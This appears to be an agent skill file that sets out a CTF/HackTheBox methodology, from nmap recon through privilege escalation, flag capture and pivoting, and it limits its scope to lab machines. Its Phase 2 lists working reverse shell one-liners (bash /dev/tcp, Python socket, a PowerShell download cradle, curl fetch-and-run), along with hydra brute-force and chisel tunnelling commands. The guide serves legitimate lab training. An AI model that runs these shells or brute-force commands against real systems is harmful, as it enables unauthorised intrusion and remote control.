---
name: ctf-playbook
description: Complete HackTheBox / CTF machine methodology - enum, initial access, Linux & Windows privesc, flag capture, pivot. The playbook for finishing a box.
---

# CTF Playbook (HTB / TryHackMe / CTF)

The complete playbook for owning a lab machine from zero to flag. Adapt the phases to the machine's difficulty — easy boxes often skip straight to Phase 3.

---

## Scope & Authorization reminder

| Rule | Detail |
|---|---|
| Lab machines only | Only IPs given by the lab/CTF platform. Never touch other networks, real internet hosts, or the platform infrastructure itself. |
| No destructive ops | Do not format drives, wipe flags, or crash the machine irreversibly (some CTFs allow resets — prefer that over damage). |
| No cheating | Do not read writeups for the machine you are solving. Use general methodology, not machine-specific answers. |
| No lateral pivots | Do not pivot beyond the lab network into other environments. |
| Notes | Take structured notes per phase; this is your report and your solution path. |

---

## Roadmap

```
Phase 0 Recon (nmap, UDP, service fingerprint)
  → Phase 1 Web enumeration (if web)
  → Phase 2 Initial access
  → Phase 3 Privilege escalation (Linux or Windows)
  → Phase 4 Flag capture
  → Phase 5 Pivot (if multi-machine)
  → Phase 6 Report
```

---

## Phase 0 — Recon (exhaustive)

```bash
# TCP all ports, version + default scripts (always do full range)
nmap -sC -sV -p- --min-rate 5000 -T4 -oN nmap_full.txt <IP>

# Top UDP ports (slower; only if TCP looks thin)
sudo nmap -sU -sV --top-ports 100 -T4 -oN nmap_udp.txt <IP>

# Quick spot-check for missed things (fragmented / decoy)
sudo nmap -sS -f -p 1-65535 -T4 -oN nmap_frag.txt <IP>

# Read the results
cat nmap_full.txt
```

Always do `-p-` (all 65535 TCP ports) before moving on. Missing a high port is the #1 reason for getting stuck.

### Service fingerprints

For each open port, do one of:

```bash
# Banner grab
nc -nv <IP> <PORT>
# Or check for HTTP
curl -sI "http://<IP>:<PORT>/" | head -20
# Or check for SMB
nmap -p 445 --script=smb-os-discovery,smb-vuln-* -oN smb.txt <IP>
```

Record: service, version, banner, any obvious creds/enums visible.

### Directory/hostname discovery

```bash
# DNS reverse lookup / subdomain bruteforce if DNS is open
nmap -sC -sV -p 53 -T4 <IP>
gobuster dns -d <domain> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 20
# Virtual host bruteforce if port 80/443 reveals a domain
gobuster vhost -u "http://<IP>/" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 20
```

---

## Phase 1 — Web enumeration (if web)

```bash
# Directory enumeration
gobuster dir -u "http://<IP>/":<PORT>/ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt \
  -t 20 -x php,html,txt,bak,old,zip,sql -o gobuster.txt

# Subdomain enumeration if a domain is known
gobuster dir -u "http://<domain>/":<PORT>/ -w /usr/share/seclists/Discovery/Web-Content/big.txt \
  -t 20 -o gobuster_dom.txt

# Sensitive files
ffuf -u "http://<IP>/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/quickhits.txt \
  -mc 200,301,302,403 -t 10 -o ffuf_hits.json

# CMS detection
nuclei -u "http://<IP>":<PORT>/ -t technologies/ -silent
# Or manual: check /wp-admin, /admin, /manager, /index.php, /robots.txt
```

Look for: default creds, exposed config, admin panels, upload forms, source disclosure, API docs.

---

## Phase 2 — Initial access

Work down this list based on Phase 0/1 findings:

| Attack class | When | Command |
|---|---|---|
| Default/weak creds | Common service, known banner | `hydra -l admin -P /usr/share/seclists/Passwords/Default-Credentials/ssh-betterdefaultpasslist.txt <IP> ssh` |
| Brute force | No lockout observed | `hydra -L users.txt -P passwords.txt <IP> <service> -t 4 -w 3` |
| Known CVE | Version in banner | `nuclei -u http://<IP>:<PORT> -t cves/ -silent` then `searchsploit <service> <version>` |
| Web vuln | Injection/upload found | See [web-exploit](../web-exploit/SKILL.md) and [ssrf-lfi](../ssrf-lfi/SKILL.md) |
| Reverse shell | RCE achieved | `nc -lvnp 4444` + payload on target (e.g. `bash -c 'bash -i >& /dev/tcp/<YOURIP>/4444 0>&1'`) |
| Auth bypass | JWT/OAuth/session flaws | See [auth-attacks](../auth-attacks/SKILL.md) |

### Reverse shell quick recipes

```bash
# Set up listener
nc -lvnp 4444

# Bash
bash -c 'bash -i >& /dev/tcp/<YOURIP>/4444 0>&1'
# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<YOURIP>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
# PowerShell (Windows)
powershell -c "IEX(New-Object System.Net.WebClient).DownloadString('http://<YOURIP>/shell.ps1')"
# Curl-based file drop
curl http://<YOURIP>/shell.sh -o /tmp/s.sh && chmod +x /tmp/s.sh && /tmp/s.sh
```

Upgrade to a full TTY once you have a shell:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then Ctrl+Z, and in local shell:
stty raw -echo; fg
export TERM=xterm-256color
```

---

## Phase 3 — Privilege escalation

### 3.1 Linux (see [privesc-unix](../privesc-unix/SKILL.md) for full checklist)

Quick wins first, in this order:

```bash
# 1. Sudo misconfig
sudo -l
# 2. SUID/SGID binaries
find / -perm -4000 -type f 2>/dev/null | head -30
# 3. Cron jobs
crontab -l; ls -la /etc/cron*; cat /etc/crontab
# 4. Capabilities
getcap -r / 2>/dev/null
# 5. Kernel
uname -r; cat /etc/os-release | head -5
# 6. Automation tools
automated_recon (linpeas if available)
```

### 3.2 Windows (see [privesc-windows](../privesc-windows/SKILL.md) for full checklist)

```powershell
# winPEAS (upload and run)
# Or manual: services, scheduled tasks, AlwaysInstallElevated, tokens
whoami /priv
whoami /groups
systeminfo | findstr /B /C:"OS" /C:"Hotfix"
```

Potato-family token impersonation when `SeImpersonatePrivilege` is enabled.

---

## Phase 4 — Flag capture

```bash
# Linux
cat /root/root.txt; cat /home/*/user.txt; find / -name "*.txt" -path "*flag*" 2>/dev/null | head -5
# Windows
type C:\Users\Administrator\Desktop\root.txt 2>$null
type C:\Users\*\Desktop\user.txt 2>$null
dir C:\ /s /b | findstr -i "flag"
```

Save the flag string and, if needed, a screenshot of the flag file for the platform.

---

## Phase 5 — Pivot (multi-machine)

If the lab is multi-host:

```bash
# Check for other subnets / routes
ip route; ip addr; cat /etc/resolv.conf

# Try to reach other machines from the owned box
ping -c 2 <next_machine_ip>
# Or scan from the owned box
nmap -sT -p 22,80,443,445,3389 <next_machine_subnet/24> -oN pivot_scan.txt
```

Tunneling (see [lateral-movement](../lateral-movement/SKILL.md) for details):

```bash
# chisel: forward port from owned box to attacker
chisel server -p 8000 --reverse     # on your box
chisel client <YOURIP>:8000 R:<localport>:<next_machine_ip>:<targetport>   # on owned box
# socat: simple port forward
socat TCP-LISTEN:8080,fork TCP:<next_machine_ip>:80
```

---

## Phase 6 — Report

Document: recon findings, initial access path, privesc path, flag, tools used. Include:

- Exact commands for every step (reproducible).
- Screenshots for each major milestone (initial shell, root/admin, flag).
- Any artifacts (files modified, processes spawned) for cleanup.

---

## Verification

- [ ] Flag captured and read from disk (not just guessed).
- [ ] Root/admin shell demonstrated with `id` / `whoami` output.
- [ ] Every step is reproducible (commands recorded).
- [ ] No cheating — no writeups consulted, no flags brute-forced from platform hints.

---

## Common failures

| Failure | Fix / alternative |
|---|---|
| Stuck at "nothing found" | Re-scan with all ports (`-p-`), check UDP top-100, look for non-HTTP protocols (SMB, LDAP, FTP, RDP, SMTP, NFS) |
| Web app gives nothing | Try different methods (`OPTIONS`, `TRACE`), alternate ports (8080, 8000, 9000, 3000, 5000), path fuzzing with bigger wordlists, or look for API endpoints |
| Nmap slow / hangs | Use `-T4 --min-rate 5000`, `-Pn` to skip ping, or reduce port range; if UDP, use `--top-ports 50` |
| Shell drops quickly | Use a more stable shell (python pty, socat, or use `stty raw -echo; fg` to keep it alive); add a `while true` loop for reconnection |
| Privesc vector not obvious | Re-run checklist; look for cron, SUID, capabilities, writable configs, kernel exploits, or misconfigured services (mysql/redis/elastic) |
| Flag not found | Check `/root`, `/home/*`, `C:\Users\*\Desktop`, environment variables, running processes, DB contents, or in-memory strings |
| Stuck ≥ 30 min on one thing | Change approach — go back to Phase 0 recon for anything missed; CTFs rarely reward brute force |
| Machine resets | Save your notes; some CTFs allow reset; use the reset function rather than attacking infrastructure |

---

## Definition of done

- [ ] Flag captured (root + user flag if available).
- [ ] Root/admin shell achieved and demonstrated.
- [ ] Full path documented (recon → initial → privesc → flag).
- [ ] No cheating, no destructive ops, no out-of-lab network access.
- [ ] All commands and evidence saved for the report/writeup.
